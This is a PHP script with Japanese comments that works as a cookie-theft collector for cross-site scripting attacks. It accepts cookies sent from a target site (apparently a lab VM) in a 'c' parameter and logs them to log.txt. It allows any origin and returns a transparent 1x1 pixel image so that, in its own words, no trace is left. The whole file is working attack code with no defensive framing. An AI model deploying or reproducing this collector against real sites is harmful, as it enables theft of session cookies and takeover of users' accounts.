<?php
// VM (Site A) からのクロスドメインリクエストを許可する
// (VMのIPアドレスが 192.168.x.x の場合。不明なら '*' でもOK)
header('Access-Control-Allow-Origin: *'); 

// VMから 'c' というパラメータでCookieが送られてくるのを待つ
if (isset($_GET['c'])) {
    $data = $_GET['c'];

    // 受け取った情報を 'log.txt' に追記する
    // (パーミッションエラーが出る場合、事前に空の log.txt を作り、
    //  dockerコンテナ内から 'chmod 777 /var/www/html/log.txt' が必要かも)
    file_put_contents('log.txt', $data . "\n", FILE_APPEND);
}

// 痕跡を残さないよう、透明な1x1ピクセル画像を返す
header('Content-Type: image/gif');
echo base64_decode('R0lGODlhAQABAJAAAP8AAAAAACH5BAUQAAAALAAAAAABAAEAAAICRAEAOw==');
?>